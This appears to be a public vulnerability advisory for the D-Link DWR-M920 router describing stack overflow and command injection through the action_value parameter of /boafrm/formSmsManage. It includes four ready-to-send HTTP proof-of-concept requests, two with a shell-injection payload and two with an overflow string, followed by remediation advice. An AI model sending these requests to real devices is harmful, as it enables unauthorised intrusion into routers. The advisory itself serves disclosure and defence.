# vendor: D-Link

product: DWR-M920

version: v1.1.5、V1.1.7

type: Stack Overflow and Command injection



# Vulnerability Description

A vulnerability has been found in D-Link DWR-M920 V1.1.50、V1.1.70. This vulnerability can be triggered through the route **/boafrm/formSmsManage**. The manipulation of the argument **action_value** leads to stack overflow and command injection. The attack is possible to be carried out remotely. The exploit has been disclosed to the public and may be used.



# Vulnerability Details

v1.1.50:

The **sub_41C8E8** function retrieves the **action_value** parameter from the user request. The parameter is passed to the sprintf function without any length check, which may overflow the stack-based buffer result. Then, the result variable is passed to the system function without any check, which may cause command injection.

<img width="991" height="818" alt="屏幕截图 2026-05-18 034444" src="https://github.com/user-attachments/assets/e41e6863-74d1-4efc-8ed8-edc2cb9e563f" />




The **sub_41C9F4** function retrieves the **action_value** parameter from the user request. The parameter is passed to the sprintf function without any length check, which may overflow the stack-based buffer v2. Then, the v2 variable is passed to the system function without any check, which may cause command injection.

<img width="1128" height="716" alt="屏幕截图 2026-05-18 034601" src="https://github.com/user-attachments/assets/61c39d91-da6d-4721-8f2c-a5cd08696e78" />




v1.1.70:

The **sub_41EC58** function retrieves the **action_value** parameter from the user request. The parameter is passed to the sprintf function without any length check, which may overflow the stack-based buffer result. Then, the result variable is passed to the system function without any check, which may cause command injection.

<img width="995" height="920" alt="屏幕截图 2026-05-18 035200" src="https://github.com/user-attachments/assets/df219c58-89cb-4fd0-8fb8-c583c4dee7d9" />




The **sub_41ED78** function retrieves the **action_value** parameter from the user request. The parameter is passed to the sprintf function without any length check, which may overflow the stack-based buffer v3. Then, the v3 variable is passed to the system function without any check, which may cause command injection.

<img width="1064" height="853" alt="屏幕截图 2026-05-18 035307" src="https://github.com/user-attachments/assets/189787f7-dcca-476d-bae7-1a3c37a3f58b" />




# Reproduction

First, visit `http://192.168.145.157:8080/sms_inbox.htm` ，send the `poc` to trigger the crash or execute the command.



poc1:

command injection

```
POST /boafrm/formSmsManage HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 74
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.145.157:8080/sms_inbox.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=WvT4tL6z41Z5G/QG8eZ1GnQK
Connection: close

action_id=readMsg&action_value=; ls > /sms.txt #
```



poc2:

stack overflow

```
POST /boafrm/formSmsManage HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 74
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.145.157:8080/sms_inbox.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=WvT4tL6z41Z5G/QG8eZ1GnQK
Connection: close

action_id=readMsg&action_value=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```





poc3:

command injection

```
POST /boafrm/formSmsManage HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 74
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.145.157:8080/sms_inbox.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=WvT4tL6z41Z5G/QG8eZ1GnQK
Connection: close

action_id=delete&action_value=; ls > /sms.txt #
```



poc4:

stack overflow

```
POST /boafrm/formSmsManage HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 74
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.145.157:8080/sms_inbox.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=WvT4tL6z41Z5G/QG8eZ1GnQK
Connection: close

action_id=delete&action_value=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```


<img width="682" height="173" alt="image" src="https://github.com/user-attachments/assets/b26caecb-5ffc-4959-ae96-8d5b35def231" />




# fix

Do not pass untrusted input directly to `system()`. Instead, validate and sanitize the token `i`:

- Allow only expected characters (e.g., digits, commas, spaces) – for AT+CMGD, the parameter should be a numeric message index.
- Reject any input containing shell metacharacters (`;`, `|`, `&`, `$`, ```, `(`, `)`, `<`, `>`, etc.).
- If possible, avoid `system()` entirely and use a safer API (e.g., `execve` with explicit arguments, or a dedicated library function for AT commands).

### Length Check Improvement

The existing check `strlen(result) < 513` ensures the total input length is bounded, but individual tokens can still be long enough to overflow `v7` when prefixed with `"at-cmd AT+CMGD="`. After splitting with `strtok`, also check each token's length
